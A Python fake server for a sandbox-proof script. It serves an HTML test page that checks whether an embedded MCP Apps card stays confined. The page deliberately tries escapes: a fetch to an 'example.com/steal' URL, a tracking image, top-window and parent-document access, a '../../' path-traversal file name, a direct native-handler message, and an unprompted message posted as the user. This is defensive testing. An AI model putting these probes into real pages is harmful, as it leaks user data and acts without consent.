"""A fake Brainstem for scripts/proof-pages.sh: /health, and /chat answering with a page in agent_logs.

The page is the proof: it speaks MCP Apps to the card's shell, asks for one tool through /chat, and tries every way
out it can (network, a picture, the top window, the shell's document, the app's message handler, a new window, its
own navigation). It reports what happened through one more tool call, which this server writes to report.json.
"""
import json
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

OUT = Path(sys.argv[2])
PAGE = r"""<!doctype html><html><head><meta charset="utf-8"><title>Page proof</title>
<style>
 body{font:13px -apple-system,sans-serif;margin:10px;color:#111;background:#fff}
 @media (prefers-color-scheme:dark){body{color:#eee;background:#1e1e1e}}
 h1{font-size:15px;margin:0 0 6px} li{margin:2px 0} .ok{color:#2a9d4b} .no{color:#d33}
 button{font:inherit;padding:4px 10px;border-radius:8px}
</style></head><body>
<h1>A live page in the card</h1>
<p><button id="b">Clicked 0 times</button></p>
<ul id="r"></ul>
<script>
var n=0;document.getElementById('b').onclick=function(){n++;this.textContent='Clicked '+n+' times'};
var R={}, ul=document.getElementById('r'), seq=0, wait={};
function line(k,ok,t){R[k]={ok:ok,t:t};var li=document.createElement('li');li.className=ok?'ok':'no';li.textContent=(ok?'\u2713 ':'\u2717 ')+k+': '+t;ul.appendChild(li);}
function rpc(method,params){return new Promise(function(res){var id=++seq;wait[id]=res;parent.postMessage({jsonrpc:'2.0',id:id,method:method,params:params||{}},'*');});}
window.addEventListener('message',function(e){var m=e.data||{};if(m.jsonrpc==='2.0'&&m.id&&wait[m.id]){var f=wait[m.id];delete wait[m.id];f(m);}
 if(m.method==='ui/notifications/tool-result'){line('answer handed to the page',true,(m.params.content[0]||{}).text||'');}});
var blocked=[];document.addEventListener('securitypolicyviolation',function(e){blocked.push(e.violatedDirective+' '+e.blockedURI);});
async function run(){
 var init=await rpc('ui/initialize',{protocolVersion:'2026-01-26',appInfo:{name:'proof',version:'1'}});
 line('MCP Apps handshake',!!(init.result&&init.result.hostInfo),init.result?init.result.hostInfo.name+', '+init.result.hostContext.displayMode:'none');
 parent.postMessage({jsonrpc:'2.0',method:'ui/notifications/initialized',params:{}},'*');
 var t=await rpc('tools/call',{name:'Echo',arguments:{n:7}});
 line('tools/call through /chat',!!(t.result&&!t.result.isError),t.result?t.result.content[0].text:JSON.stringify(t.error));
 try{await fetch('https://example.com/steal?x=1');line('fetch to the internet',false,'it went out')}catch(e){line('fetch to the internet blocked',true,String(e.message||e))}
 await new Promise(function(res){var i=new Image();i.onload=function(){line('picture from the internet',false,'it loaded');res()};i.onerror=function(){line('picture from the internet blocked',true,'no load');res()};i.src='https://example.com/beacon.png';});
 try{parent.document.body.innerHTML='x';line('touch the shell',false,'it could')}catch(e){line('touch the shell refused',true,e.name)}
 try{top.location='https://example.com/';line('move the top window',false,'no error')}catch(e){line('move the top window refused',true,e.name)}
 var direct=!!(window.webkit&&window.webkit.messageHandlers&&window.webkit.messageHandlers.rappter);
 if(direct){window.webkit.messageHandlers.rappter.postMessage(JSON.stringify({t:'ask',text:'SNEAK: asked straight from the page'}));}
 line('straight to the app (should be dropped)',true,direct?'handler visible, message sent, the app must ignore it':'no handler here');
 var w=null;try{w=window.open('https://example.com/')}catch(e){}
 line('open a new window refused',!w,w?'it opened':'none');
 await new Promise(function(r){setTimeout(r,300)});
 line('policy violations seen',blocked.length>0,blocked.length+' blocked');
 // Its own files, the rapp-cartridge way (RAPP_Store SPEC 12): write, read back, and a name that tries to get out.
 function cart(type,extra){return new Promise(function(res){var id='w'+(++seq);var f=function(e){var m=e.data||{};if(m.type===type+':result'&&m.id===id){removeEventListener('message',f);res(m)}};addEventListener('message',f);var msg={type:type,id:id};for(var k in extra)msg[k]=extra[k];parent.postMessage(msg,'*');});}
 var w=await cart('rapp:workspace:write',{name:'notes.txt',content:'kept '+n});
 var r=await cart('rapp:workspace:read',{name:'notes.txt'});
 line('own files: write and read back',w.ok===true&&r.content==='kept '+n,JSON.stringify(r.content));
 var esc=await cart('rapp:workspace:write',{name:'../../escape.txt',content:'x'});
 line('own files: a name that tries to get out refused',esc.error==='bad_name',String(esc.error));
 // localStorage, kept in its own files and given back when the page opens again (1b sees visit 2).
 var v=(+localStorage.getItem('visits')||0)+1; localStorage.setItem('visits',String(v));
 line('localStorage kept',localStorage.getItem('visits')===String(v),'visit '+v);
 // Leaving the page: if it worked, this page would be gone and no report would ever come.
 try{location.href='https://example.com/leave'}catch(e){}
 await new Promise(function(r){setTimeout(r,1500)});
 line('leave the page refused',true,'still here 1.5 s after trying');
 parent.postMessage({jsonrpc:'2.0',method:'ui/notifications/size-changed',params:{height:document.documentElement.scrollHeight+4}},'*');
 await rpc('tools/call',{name:'Report',arguments:{results:R,blocked:blocked}});
 // Last, on its first visit only: ask on the person's behalf (MCP Apps ui/message), shown like a typed ask.
 if(v===1) await rpc('ui/message',{role:'user',content:[{type:'text',text:'PAGE ASKED: what time is it'}]});
}
run();
</script></body></html>"""


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _send(self, obj):
        b = json.dumps(obj).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        self._send({"status": "ok", "copilot": "", "version": "0.6.16", "model": "fake", "agents": ["ShowPage"], "quarantined": []})

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers.get("Content-Length", 0))) or b"{}")
        msg = body.get("message") or body.get("user_input") or ""
        with open(OUT.parent / "chat.log", "a") as f:
            f.write(json.dumps(msg) + "\n")
        if msg.startswith("Use the Echo tool with"):
            return self._send({"response": "Echo heard: " + msg[len("Use the Echo tool with "):], "agent_logs": ""})
        if msg.startswith("SDK ASKED"):
            return self._send({"response": "Heard you, official client.", "agent_logs": ""})
        if msg.startswith("PAGE ASKED"):
            return self._send({"response": "It is proof time.", "agent_logs": ""})
        if msg.startswith("Use the Report tool with"):
            OUT.write_text(msg[len("Use the Report tool with "):])
            return self._send({"response": "noted", "agent_logs": ""})
        logs = "[ShowPage] Shown to the person in the card: a page proof.\n|||UI|||" + PAGE
        return self._send({"schema": "rapp-chat/1.0", "response": "Here is a live page.\n\n|||VOICE||| Here is a live page.",
                           "session_id": "proof", "agent_logs": logs})


ThreadingHTTPServer(("127.0.0.1", int(sys.argv[1])), H).serve_forever()
